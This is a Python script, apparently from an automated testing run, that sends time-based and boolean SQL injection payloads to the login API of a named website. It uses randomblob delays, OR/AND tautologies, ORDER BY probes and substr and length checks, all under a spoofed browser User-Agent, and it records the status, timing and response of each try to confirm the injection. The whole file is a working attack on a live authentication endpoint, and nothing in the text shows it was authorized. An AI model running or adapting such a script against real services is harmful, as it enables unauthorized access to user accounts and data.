#!/usr/bin/env python3
"""Intent 245816 run3: timing + boolean SQLi differentiation on richguyone POST /api/auth."""
import json, time, urllib.request, urllib.error, datetime

BASE = "https://richguyone.com"
URL = BASE + "/api/auth"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"

def post(payload, timeout=40):
    body = json.dumps(payload).encode()
    req = urllib.request.Request(URL, data=body, method="POST", headers={
        "Content-Type": "application/json", "Accept": "application/json",
        "Origin": BASE, "Referer": BASE + "/", "User-Agent": UA})
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, round(time.time()-t0, 2), r.read()[:300].decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, round(time.time()-t0, 2), e.read()[:300].decode("utf-8", "replace")
    except Exception as e:
        return 0, round(time.time()-t0, 2), repr(e)[:200]

print("START", datetime.datetime.now(datetime.timezone.utc).isoformat(), flush=True)

tests = [
    ("t_base_admin", {"username": "admin", "password": "x"}),
    ("t_true_blob", {"username": "' OR 1=randomblob(300000000) -- ", "password": "x"}),
    ("t_false_blob", {"username": "' OR 1=randomblob(1) -- ", "password": "x"}),
    ("t_true_blob2", {"username": "x' OR 1=randomblob(300000000) -- ", "password": "x"}),
    ("t_admin_and_blob", {"username": "admin' AND 1=randomblob(300000000) -- ", "password": "x"}),
    ("t_dup_true", {"username": "' OR 1=randomblob(300000000) -- ", "password": "x"}),
    ("t_dup_false", {"username": "' OR 1=randomblob(1) -- ", "password": "x"}),
    ("b_or_true", {"username": "zz' OR '1'='1' -- ", "password": "x"}),
    ("b_or_false", {"username": "zz' OR '1'='2' -- ", "password": "x"}),
    ("b_and_true_nc", {"username": "admin' AND 'a'='a", "password": "x"}),
    ("b_and_false_nc", {"username": "admin' AND 'a'='b", "password": "x"}),
    ("b_no_comment_quote", {"username": "admin' AND 1=2", "password": "x"}),
    ("b_orderby", {"username": "admin' ORDER BY 1 -- ", "password": "x"}),
    ("b_orderby999", {"username": "admin' ORDER BY 999 -- ", "password": "x"}),
    ("b_substr_true", {"username": "admin' AND substr(username,1,1)='o' -- ", "password": "x"}),
    ("b_substr_false", {"username": "admin' AND substr(username,1,1)='z' -- ", "password": "x"}),
    ("b_len_gt", {"username": "admin' AND length(username)>100 -- ", "password": "x"}),
    ("b_len_lt", {"username": "admin' AND length(username)<100 -- ", "password": "x"}),
    ("u_zz_plain", {"username": "zz", "password": "x"}),
]

for name, payload in tests:
    st, dt, b = post(payload)
    print(name, "|", st, dt, "|", b.replace("\n", " ")[:200], flush=True)
    time.sleep(0.8)

print("END", datetime.datetime.now(datetime.timezone.utc).isoformat(), flush=True)
